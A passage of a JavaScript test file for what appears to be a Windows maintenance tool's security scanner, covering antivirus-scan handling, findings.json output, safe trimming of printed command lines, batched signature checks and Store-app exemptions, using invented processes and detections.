      extensions: slow(list()), hosts: slow(list()), av: slow({ detections: [], failed: [], summary: '' }),
    },
  });
  assert.equal(most, 4);
});

test('the antivirus scan runs only when asked, and what it finds counts', async () => {
  const file = H('a\\b.exe');
  let asked = 0;
  const avScan = async () => {
    asked++;
    return { ran: true, clean: false, detections: [{ id: '2', name: 'Invented.A', at: STARTED, path: file }], complete: true, failed: [], summary: 'quick scan: found threats' };
  };
  await world({ over: { avScan } });
  assert.equal(asked, 0);
  const r = await world({ over: { avScan }, avScan: true, files: { [file]: 1 } });
  assert.equal(asked, 1);
  assert.equal(byPath(r, file).severity, 'likely');
  assert.match(renderSecurity(r), /quick scan: found threats/);
});

// ---------------------------------------------------------------- the command

test('scan security needs an open security-scan run, writes findings.json and prints the report', async (t) => {
  const env = { PC_CARE_HOME: path.join(tmpHome(t), 'data') };
  const call = async (argv) => {
    const io = {
      env, out: [], err: [],
      scanCtx: async (i, run) => ({
        platform: 'win32', home: HOME, env: ENV, now: NOW, exec: fakeExec(() => ({ code: 1 })), fs: memFs({}, { platform: 'win32' }),
        isAdmin: false, scope: run.scope, scanStartedAt: Date.now(), log: () => {},
      }),
    };
    io.stdout = { write: (s) => io.out.push(s) };
    io.stderr = { write: (s) => io.err.push(s) };
    const code = await main(argv, io);
    return { code, out: io.out.join(''), err: io.err.join('') };
  };
  assert.equal((await call(['scan', 'security'])).code, 1);
  assert.equal((await call(['scan', 'security', '--session', 's1'])).code, 1);
  await call(['run', 'start', '--session', 's1', '--skill', 'disk-cleanup', '--scope', HOME]);
  assert.match((await call(['scan', 'security', '--session', 's1'])).err, /security-scan run/);
  await call(['run', 'end', '--session', 's1']);
  const started = await call(['run', 'start', '--session', 's1', '--skill', 'security-scan', '--scope', HOME]);
  const id = /run (\S+) started/.exec(started.out)[1];
  const r = await call(['scan', 'security', '--session', 's1']);
  assert.equal(r.code, 0, r.err);
  assert.match(r.out, /Not everything was checked:/);
  assert.match(r.err, /Scanning: /);
  const doc = JSON.parse(fs.readFileSync(path.join(env.PC_CARE_HOME, 'runs', id, 'findings.json'), 'utf8'));
  assert.deepEqual(Object.keys(doc).sort(), ['avStatus', 'findings', 'needsAdmin', 'notes', 'partial', 'scannedAt']);
});

test('a printed command is cut to 200 characters and holds nothing invisible', async () => {
  const file = H('AppData\\Roaming\\x.exe');
  const commandLine = `"${file}" ${'-v '.repeat(200)}\u202Eexe`;
  const r = await world({ procs: [proc(file, { commandLine })], sigs: { [file]: UNSIGNED } });
  const line = renderSecurity(r).split('\n').find((l) => l.includes('Command: '));
  assert.ok(line.trim().length <= 'Command: '.length + 200, String(line.length));
  assert.doesNotMatch(line, /\u202E/);
});

test('program signatures are asked for in small groups, at most four at a time, so large files do not run out of time together', async () => {
  const files = Array.from({ length: 60 }, (_, i) => `C:\\apps\\p${i}.exe`);
  const extra = Array.from({ length: 30 }, (_, i) => `C:\\apps\\e${i}.exe`);
  let now = 0;
  let most = 0;
  const sizes = [];
  const slow = async (n, value) => {
    sizes.push(n);
    most = Math.max(most, ++now);
    await new Promise((resolve) => setImmediate(resolve));
    now--;
    return value;
  };
  await world({
    procs: files.map((f) => proc(f)), entries: extra.map((f) => auto(f)),
    over: {
      signProcesses: async (rows) => slow(new Set(rows.map((p) => p.path)).size, { items: rows.map((p) => ({ ...p, signature: DEV })), complete: true, failed: [] }),
      signatures: async (paths) => slow(paths.length, { map: new Map(paths.map((p) => [p, DEV])), complete: true, failed: [] }),
    },
  });
  assert.equal(most, 4);
  assert.ok(Math.max(...sizes) <= 12, String(sizes));
  assert.equal(sizes.reduce((a, b) => a + b, 0), 90);
});

test('a command is shown for what is suspicious or likely, not for every program that is merely worth a look', async () => {
  const file = H('AppData\\Local\\Tool\\t.exe');
  const r = await world({ procs: [proc(file)], sigs: { [file]: DEV } });
  assert.doesNotMatch(renderSecurity(r), /Command:/);
});

test('a Store app is signed as a package, so its files having no signature of their own says nothing', async () => {
  const file = 'C:\\Program Files\\WindowsApps\\Invented.App_1.0_x64__abc\\app.exe';
  assert.deepEqual((await world({ procs: [proc(file)], sigs: { [file]: UNSIGNED } })).findings, []);
  // a bad signature there still counts, and so does a look-alike of that folder
  assert.equal((await world({ procs: [proc(file)], sigs: { [file]: { status: 'invalid' } } })).findings.length, 1);
  const fake = H('WindowsApps\\app.exe');
  assert.equal((await world({ procs: [proc(fake)], sigs: { [fake]: UNSIGNED } })).findings.length, 1);
});

test('an antivirus detection overrides suppression altogether, so every sign of the file is shown', () => {
  const file = subject({ path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4\\m.exe', signature: MS });
  assert.equal(judge(file, sig('av-detection', 'user-writable-location')).reasons.length, 2);
});

test('an uncertain entry adds nothing to a program of its own either', async () => {
  const file = 'C:\\apps\\a.exe';
  const r = await world({ entries: [auto(file, { uncertain: true })], sigs: { [file]: DEV } });
  assert.deepEqual(r.findings, []);
  assert.ok(r.notes.some((n) => /not fully understood/.test(n)));
});
